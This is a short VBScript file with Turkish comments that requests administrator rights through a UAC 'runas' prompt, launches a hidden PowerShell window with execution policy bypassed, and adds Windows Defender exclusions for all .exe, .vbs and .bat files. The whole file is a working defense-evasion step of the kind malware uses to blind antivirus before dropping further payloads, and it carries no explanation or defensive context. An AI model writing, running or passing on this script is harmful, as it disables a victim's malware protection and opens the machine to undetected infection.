Set UAC = CreateObject("Shell.Application")
Set WshShell = CreateObject("WScript.Shell")

' PowerShell komutunu hazırla
psCommand = "Start-Process powershell -ArgumentList '-ExecutionPolicy Bypass -Command ""Add-MpPreference -ExclusionExtension "".exe""; Add-MpPreference -ExclusionExtension "".vbs""; Add-MpPreference -ExclusionExtension "".bat""""' -Verb RunAs -WindowStyle Hidden"

' Yönetici olarak çalıştır
UAC.ShellExecute "powershell", "-Command """ & psCommand & """", "", "runas", 0